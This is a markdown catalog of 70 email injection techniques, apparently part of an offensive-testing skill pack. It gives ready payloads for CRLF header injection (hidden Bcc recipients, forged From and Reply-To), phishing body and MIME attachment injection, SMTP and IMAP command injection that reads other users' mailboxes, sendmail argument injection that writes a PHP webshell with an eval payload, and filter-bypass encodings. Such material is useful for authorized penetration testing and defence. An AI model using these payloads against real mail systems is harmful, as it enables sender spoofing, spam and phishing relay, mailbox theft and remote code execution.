# Email Injection Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload and when to use it. Grouped §A–§J across the six variants × injection
point × impact. Foundation is OWASP WSTG-INPV-10 and the mail RFCs; advanced
entries draw on HackTricks, PayloadsAllTheThings, Sonar's `mail()` research, and
the 2016 PwnScriptum CVEs. CR/LF byte mechanics and the encoding ladder are in
`../crlf-injection` — here we apply them. Replace every destination with **your
own inbox/OAST host**, and treat anything that would deliver live mail to a real
recipient as **lab/authorized-only**. Legend: `‹…›` placeholder · `▸` technique ·
`⚑` gotcha · `★` high-signal.

> **Count check:** §A 8 · §B 7 · §C 8 · §D 6 · §E 6 · §F 5 · §G 8 · §H 7 · §I 7 ·
> §J 8 = **70** distinct techniques. Pick by injection point (`02`) and sink
> class (`01` §2). `%0a`/`%0d%0a`/`%0d` are shown URL-encoded; send the raw byte
> in non-URL contexts.

---

## §A — Detection & delimiter probes (mail context)

**▸ A1. Lone-LF canary header ★.** The first probe in any mail field — bare `\n`
terminates the header line on PHP `mail()` and most Unix MTAs.
```
John%0aX-Canary-zqxj9:1
```
Receive the mail; a `X-Canary-zqxj9: 1` header in the source = injection confirmed.

**▸ A2. Full-CRLF canary.** When lone LF is stripped but full CRLF passes (or vice
versa) — probe both.
```
John%0d%0aX-Canary-zqxj9:1
```

**▸ A3. Lone-CR canary.** Some parsers split on `\r` alone; cheap to try third.
```
John%0dX-Canary-zqxj9:1
```

**▸ A4. Recipient-echo probe ★.** More reliable than a custom header — route a copy
to yourself; a delivered message *is* the confirmation.
```
John%0aBcc:‹you›@oast.site
```

**▸ A5. Body-reach probe.** Double break jumps into the body; a marker appearing in
the body (not headers) proves you reached `\r\n\r\n`.
```
John%0a%0aINJECTED-BODY-zqxj9
```

**▸ A6. SMTP/IMAP reply-echo probe.** For live-protocol sinks, inject a harmless
command and look for the server's tagged reply in an error/debug message.
```
INBOX%0d%0aV1 CAPABILITY%0d%0a        (IMAP: look for "* CAPABILITY ...")
```

**▸ A7. One-char-at-a-time filter probe.** Learn the filter before burning a
payload: send each of `\n` `\r` `:` `"` `<` `space` separately and note which
survive into the delivered mail / which trigger a 500 or address-reject.

**▸ A8. Address-validator fuzz probe ★.** Send a pseudo-valid address with quotes,
spaces and a backslash; if it's accepted, the validator is weak enough for header
*and* sendmail-arg injection (`§I`).
```
"a b\"c"@x.test            a(comment)@x.test            a@x.test%0aBcc:‹you›@oast.site
```

---

## §B — Recipient injection (silent recipients → spam / phishing relay)

> ⚑ All of §B relays mail from the target's trusted server/IP. **Lab/authorized-
> only: point every injected recipient at an address you own; never add a real
> third party.**

**▸ B1. Silent `Bcc` ★.** The flagship. Invisible in the delivered headers; adds an
envelope recipient.
```
John%0aBcc:‹you›@oast.site
```

**▸ B2. `Cc` recipient.** Visible extra recipient; shows the app concatenates
recipients.
```
John%0aCc:‹you›@oast.site
```

**▸ B3. Extra `To` recipient.** Append another `To:` or fold a second address into
the existing `To`.
```
John%0aTo:‹you›@oast.site
a@a.test,‹you›@oast.site           (comma-list, no CRLF — if the app splits on comma)
```

**▸ B4. Multiple recipients in one injection ★.** Stack several `Bcc` lines to fan
out a single request into many messages (demonstrate with **only your own**
addresses).
```
John%0aBcc:‹you›+1@oast.site%0aBcc:‹you›+2@oast.site%0aBcc:‹you›+3@oast.site
```

**▸ B5. Comma / semicolon recipient splitting.** No CRLF needed — some apps split a
single address field on `,` or `;` and add each as a recipient.
```
a@a.test,‹you›@oast.site;‹you›+2@oast.site
```

**▸ B6. Recipient in the `$to`/envelope slot.** When your input lands in `mail()`'s
`$to` or the SMTP `RCPT TO`, prepend/append recipients before the headers begin.
```
victim@app.test%0aBcc:‹you›@oast.site
```

**▸ B7. Subject/body-field recipient injection.** Recipients don't have to come from
the email field — a CRLF in the **subject** or **name** reaches the header block
too, so Bcc from there works when the address field is well-validated.
```
Welcome%0aBcc:‹you›@oast.site
```

---

## §C — Sender / identity override & spoofing

> Spoofing from the victim's own domain/IP; the server signs it, so SPF/DKIM
> often *align* — high phishing value.

**▸ C1. Override `From` ★.** Inject a second `From:` (or control the only one) to
forge the sender identity.
```
John%0aFrom:Security <security@‹victim-domain›>
```

**▸ C2. Override `Reply-To` ★.** Victim replies land in your inbox — reply-hijack
without touching the visible From.
```
John%0aReply-To:‹you›@oast.site
```

**▸ C3. Override `Return-Path` / envelope sender.** Controls bounce destination and
the envelope `MAIL FROM`; relevant to SPF alignment.
```
John%0aReturn-Path:‹you›@oast.site
```

**▸ C4. Override `Sender` / `Errors-To` / `X-Sender`.** Secondary identity headers
some clients display or route on.
```
John%0aSender:security@‹victim-domain›%0aErrors-To:‹you›@oast.site
```

**▸ C5. Display-name spoof (no CRLF).** When CRLF is filtered but the name is
rendered into `From: "‹name›" <addr>`, a lookalike display name alone phishes.
```
Support Team <support@‹victim-domain›>
```

**▸ C6. `From`-field quote/angle breakout.** Break out of `From: "‹name›" <addr>`
by closing the quote/bracket to append your own address or a new header.
```
x" <‹you›@oast.site>%0aBcc:‹you›@oast.site
x@a.test>%0aFrom:boss@‹victim-domain›
```

**▸ C7. Multiple `From`/`Reply-To` confusion.** Inject a *duplicate* identity
header; clients that honor the first vs last differ — pick the one your target MUA
displays.
```
John%0aReply-To:‹you›@oast.site%0aReply-To:noreply@‹victim-domain›
```

**▸ C8. `List-Unsubscribe` / `Auto-Submitted` / routing-header injection.** Inject
headers that change deliverability/UX (one-click unsubscribe pointing at you,
suppress auto-reply loops) — subtle but reportable integrity impact.
```
John%0aList-Unsubscribe:<https://‹you›.oast.site/u>
```

---

## §D — Body & content injection (double-CRLF)

**▸ D1. Jump to body with double break ★.** Two line breaks end the header block;
everything after is body you control.
```
John%0a%0aYou have won. Verify at https://‹you›.oast.site
```

**▸ D2. Append to an existing body.** When your field is a header but the template
adds a body after, your double-break content lands *before* the template body —
prepend a phishing lede.

**▸ D3. Full message rebuild.** From an early field (e.g. `$to`/subject), inject
headers **and** body to author the whole message (subject + from + body) in one
payload.
```
victim@app.test%0aFrom:Security <security@‹victim-domain›>%0aSubject:Action required%0a%0aClick https://‹you›.oast.site
```

**▸ D4. Link / content injection into a transactional template.** Slip a malicious
URL or instruction into a trusted receipt/reset/confirmation body — high trust,
real-domain phishing.

**▸ D5. HTML-body injection via `Content-Type` override ★.** Precede your body with
a `Content-Type: text/html` header so your injected body renders as HTML (links,
hidden text) instead of plain text.
```
John%0aContent-Type:text/html%0a%0a<a href="https://‹you›.oast.site">Verify</a>
```

**▸ D6. Encoding override (`Content-Transfer-Encoding`).** Inject
`Content-Transfer-Encoding: base64` + a base64 body to smuggle content past
naive body scanners / to control rendering.
```
John%0aContent-Transfer-Encoding:base64%0a%0aPGI+aGk8L2I+
```

---

## §E — MIME / multipart & attachment injection

**▸ E1. Force multipart + inject a part ★.** Override `Content-Type` to multipart
with a boundary you choose, then add a part — the app's original body becomes one
part, your injected part another.
```
John%0aContent-Type:multipart/mixed;boundary=zqxj%0a%0a--zqxj%0aContent-Type:text/html%0a%0a<b>phish</b>%0a--zqxj--
```

**▸ E2. Attachment injection ★.** Add a MIME part with
`Content-Disposition: attachment` + base64 payload → deliver an attachment from
the victim's domain the app never intended (demonstrate with a benign `.txt`).
```
...--zqxj%0aContent-Type:application/octet-stream%0aContent-Disposition:attachment;filename="poc.txt"%0aContent-Transfer-Encoding:base64%0a%0aUE9DCg==%0a--zqxj--
```

**▸ E3. Boundary hijack.** If the template already sets a known boundary, inject
your own `--boundary` part *inside* the existing structure instead of redefining
`Content-Type`.
```
John%0a--‹existing-boundary›%0aContent-Type:text/html%0a%0a<b>x</b>
```

**▸ E4. HTML + alternative-text part.** `multipart/alternative` with a benign text
part and a malicious HTML part — clients show the HTML, text scanners see the
benign one.

**▸ E5. Inline-image / `cid:` part.** Inject an inline part referenced by `cid:` to
track opens or render remote content (beacon) from a trusted message.

**▸ E6. Nested multipart for scanner evasion.** `multipart/mixed` wrapping
`multipart/related` to bury the malicious part where flat scanners don't descend.

---

## §F — Subject & RFC 2047 encoded-word tricks

**▸ F1. Subject CRLF → header ★.** The subject field written into `Subject:`;
a break adds any header (Bcc/From/etc.).
```
Hello%0aBcc:‹you›@oast.site
```

**▸ F2. RFC 2047 encoded-word smuggling ★.** Encode the subject as
`=?charset?B?base64?=` / `=?charset?Q?qp?=` so a per-field CR/LF filter that scans
the *decoded* vs *raw* bytes differently is bypassed; the MUA decodes it back.
```
=?utf-8?B?SGVsbG8NCkJjYzogeW91QG9hc3Quc2l0ZQ==?=     (B64 of "Hello\r\nBcc: you@oast.site")
```
⚑ Works when the app decodes encoded-words *before* writing the header, or when a
downstream component re-decodes; test whether the break re-materializes.

**▸ F3. Encoded-word for charset confusion.** Use `=?iso-2022-jp?...?=` / UTF-7-ish
encodings so bytes become CR/LF/`<`/`>` only after the client decodes (mirrors
`../crlf-injection` unicode trick, applied to Subject).

**▸ F4. Over-long subject / folding.** Fold the subject with `\r\n ` (leading
space) to slip a continuation past a per-line filter, then break out on a later
line.
```
Hello%0d%0a X-Injected:1
```

**▸ F5. Encoded-word boundary abuse.** Split a blacklisted keyword across two
encoded-words so the raw bytes never contain `Bcc`/`Content-Type` but the decoded
value does.
```
=?utf-8?Q?Bc?==?utf-8?Q?c=3A?=‹you›@oast.site
```

---

## §G — SMTP command injection (web-to-SMTP)

> Live SMTP stream. `RCPT TO`/`MAIL FROM`/`DATA` injected here send real mail —
> **lab/authorized-only; your addresses only.**

**▸ G1. Extra `RCPT TO` ★.** Add a recipient at the envelope level before the
message's own `RCPT`.
```
a@a.test%0d%0aRCPT TO:<‹you›@oast.site>
```

**▸ G2. Override `MAIL FROM`.** Set the envelope sender → spoof + control bounces.
```
a@a.test%0d%0aMAIL FROM:<security@‹victim-domain›>
```

**▸ G3. Inject a full `DATA` block ★.** Terminate the app's command, start your own
transaction, and author the entire message.
```
a@a.test%0d%0aDATA%0d%0aSubject:Spoofed%0d%0aFrom:boss@‹victim-domain›%0d%0a%0d%0abody%0d%0a.%0d%0a
```
⚑ The lone `.` on its own line ends `DATA` — needed to make the MTA accept and
send.

**▸ G4. Full forged transaction (OWASP three-part) ★.** End the expected command,
inject `MAIL FROM`/`RCPT TO`/`DATA`+`.`, then resume so the original command stays
syntactically valid.
```
a@a.test%0d%0aMAIL FROM:<notexist@ext.test>%0d%0aRCPT TO:<‹you›@oast.site>%0d%0aDATA%0d%0aSubject:x%0d%0a%0d%0ax%0d%0a.%0d%0a
```

**▸ G5. `RSET` / session-reset injection.** Inject `RSET` to clear the app's
in-progress transaction, then start a clean one you fully control.
```
a@a.test%0d%0aRSET%0d%0aMAIL FROM:<‹you›@oast.site>
```

**▸ G6. `BDAT`/chunking injection.** On servers advertising `CHUNKING`, inject
`BDAT <n>` to deliver a body by byte count, dodging the `.`-terminator logic some
filters key on.

**▸ G7. Open-relay-style abuse via injected recipient.** If the MTA relays for the
app, an injected `RCPT TO` to an *external* domain turns the app into a relay —
demonstrate with your own external OAST address only, and report as relay abuse.

**▸ G8. Pipelining-order abuse.** Send injected commands relying on SMTP
pipelining so the app's and your commands interleave in a way the app didn't
expect (confirm the MTA's reply codes to prove execution).

---

## §H — IMAP command injection (webmail)

> Usually post-auth (CAPEC-183); the pre-auth cases (`H7`) are the prize.

**▸ H1. `mailbox`-param command injection ★.** The canonical OWASP sink: break out
of a `SELECT "‹mailbox›"` with CRLF + your own tagged command + resume.
```
read_body.php?mailbox=INBOX%22%0d%0aV1 CAPABILITY%0d%0aV2 SELECT %22INBOX&passed_id=1&startMessage=1
```
Three parts: end expected (`INBOX"`), injected (`V1 CAPABILITY`), restart expected
(`V2 SELECT "INBOX`).

**▸ H2. Arbitrary mailbox `SELECT`/`EXAMINE`.** Read another user's folder the UI
never exposes.
```
INBOX%22%0d%0aV1 SELECT %22user.victim.Sent
```

**▸ H3. `LIST`/`LSUB` enumeration.** Enumerate all mailboxes/namespaces.
```
INBOX%22%0d%0aV1 LIST %22%22 *%0d%0aV2 SELECT %22INBOX
```

**▸ H4. `FETCH` other messages ★.** Inject a `FETCH` for UIDs outside the UI's
scope to read arbitrary message bodies.
```
INBOX%22%0d%0aV1 FETCH 1:* (BODY[])%0d%0aV2 SELECT %22INBOX
```

**▸ H5. `SEARCH`/`SORT` injection.** Inject into the search string to run arbitrary
search criteria or append commands.
```
subject%22 TEXT %22x%0d%0aV1 SEARCH ALL%0d%0a
```

**▸ H6. State-changing commands (`CREATE`/`DELETE`/`RENAME`/`STORE`/`APPEND`).**
Inject folder ops or flag changes — e.g. `STORE` to mark/delete, `APPEND` to plant
a forged message in a mailbox.
```
INBOX%22%0d%0aV1 CREATE %22zqxj%0d%0aV2 SELECT %22INBOX
```

**▸ H7. Pre-auth injection via `LOGIN` params ★.** On webmail that builds
`aNN LOGIN "user" "pass"`, inject into `user`/`pass` to run commands **before
auth** (or confuse the auth state).
```
user=%22%0d%0aV1 CAPABILITY%0d%0aV2 LOGIN %22x   pass=%22x%22
```
⚑ Pre-auth reachability makes this the high-severity IMAP case; most IMAP
injection is post-auth per CAPEC-183.

---

## §I — Mailer argument injection → file write / RCE

> **Lab/authorized-only — this writes files / runs code.** Needs a PHP target
> using the local `sendmail` transport where user input reaches `mail()`'s 5th
> arg (directly, or via a vulnerable mailer lib). Mechanics in `05`.

**▸ I1. PHP `mail()` 5th-arg `-X` logfile write ★.** A `from` value concatenated
into `"-f".$input` lets you add sendmail flags. `-X` writes the full SMTP session
(which can contain PHP) to a path you choose → webshell in the webroot.
```
example@example.com -OQueueDirectory=/tmp -X/var/www/html/rce.php
```
(Sonar PoC.) The message body carries `<?php ... ?>`; browse the written file.
[Sonar](https://www.sonarsource.com/blog/why-mail-is-dangerous-in-php/)

**▸ I2. `-C` alternate-config injection.** Point sendmail at an attacker-reachable
config file to change delivery behaviour / read files.
```
example@example.com -C/tmp/evil.cf
```

**▸ I3. `-O` option injection (`QueueDirectory`, etc.).** Set arbitrary sendmail
options; `-OQueueDirectory=/tmp` pairs with `-X` to make the write reliable.
```
example@example.com -OQueueDirectory=/tmp -X/var/www/html/shell.php
```

**▸ I4. `FILTER_VALIDATE_EMAIL`-passing RCE payload ★.** A crafted address that
*passes* PHP's validator yet still smuggles flags into the argv — defeats the
"we validate the email" defense.
```
'a."'\ -OQueueDirectory=\%0D<?=eval($_GET[c])?>\ -X/var/www/html/"@a.php
```
(Sonar.) Mark strictly lab-only.

**▸ I5. PHPMailer `Sender` → RCE (CVE-2016-10033 / -10045) ★.** PHPMailer < 5.2.18
(and the < 5.2.20 bypass) passes the `Sender`/From into `mail()`'s 5th arg; a
crafted address injects `-X`.
```
"attacker\" -oQ/tmp/ -X/var/www/html/phpcode.php  x"@‹host›     (representative; exact string is version-specific)
```
[PHPMailer wiki](https://github.com/PHPMailer/PHPMailer/wiki/About-the-CVE-2016-10033-and-CVE-2016-10045-vulnerabilities) ·
[NVD CVE-2016-10033](https://nvd.nist.gov/vuln/detail/CVE-2016-10033)

**▸ I6. SwiftMailer sendmail transport (CVE-2016-10074).** Crafted `From`,
`Return-Path`, or `Sender` injects parameters into the `mail()` call; same `-X`
webshell outcome. [NVD](https://nvd.nist.gov/vuln/detail/CVE-2016-10074)

**▸ I7. zend-mail sendmail transport (CVE-2016-10034).** `Sendmail` transport lets
a crafted address inject arbitrary sendmail parameters. Same class as `I5`/`I6`
("PwnScriptum" trio). [SecurityAffairs](https://securityaffairs.com/55002/hacking/swiftmailer-phpmailer-zendmail-rce.html)

---

## §J — WAF / filter / validator bypass

Shared CR/LF encoding ladder is in `../crlf-injection` `05`; these are the
mail-specific additions.

**▸ J1. Lone LF when CRLF is stripped ★.** `replace("\r\n","")` leaves bare `\n`,
which still ends a mail header line. Try `%0a` alone first, always.
```
John%0aBcc:‹you›@oast.site
```

**▸ J2. Double / nested URL-encoding.** Front-end decodes once, the mailer decodes
again → real break (`../crlf-injection` 05 §2).
```
John%250d%250aBcc:‹you›@oast.site
```

**▸ J3. Unicode / overlong → CR/LF.** Non-ASCII that normalizes/truncates to
`\n`/`\r` on serialization (`%E5%98%8A`/`%E5%98%8D`).

**▸ J4. RFC 2047 encoded-word wrap ★.** Hide the break/keyword inside
`=?utf-8?B?...?=` so the raw value is clean; the mailer decodes it back (`§F2`).

**▸ J5. Keyword-signature evasion.** WAF blacklists `Bcc`/`Content-Type`/`MAIL FROM`
as strings → split with a null/tab, add a space before the colon, or vary case
(header names are case-insensitive).
```
John%0aB%00cc:‹you›@oast.site        John%0abCc :‹you›@oast.site
```

**▸ J6. Obs-fold continuation.** Lead the injected line with SP/HT so a per-line
filter treats it as a benign continuation while a lenient MTA still parses it.
```
John%0d%0a X-Injected:1
```

**▸ J7. Weak-validator passthrough ★.** Beat `FILTER_VALIDATE_EMAIL`/regex with
quoted-local-part, comments `(...)`, or backslash-escapes that carry CRLF or
sendmail flags into the sink (`A8`, `I4`).
```
"a\nBcc:‹you›@oast.site"@x.test        a(bcc)@x.test
```

**▸ J8. HPP / multi-field reassembly.** Split a blacklisted token across duplicate
params or two fields the app concatenates into one header (`name`+`company` →
`From`), so neither fragment trips the filter.
```
name=John%0aBc&company=c:‹you›@oast.site
```

---

## Choosing fast

- Server sends mail on my input? → §A probe, then §B (recipient) / §C (sender) /
  §D (body) / §E (MIME) by the impact you want.
- Subject-only field? → §F.
- App talks SMTP to an MTA? → §G.  Webmail/IMAP? → §H.
- PHP `mail()` with a user `from`/5th-arg, or old PHPMailer/SwiftMailer/zend-mail?
  → §I (lab-only, RCE).
- A char/keyword is filtered, or the address is "validated"? → §J and
  `../crlf-injection` `05`.
- Confirmed → weaponize and escalate in `06`; grab ready payloads from `07`.
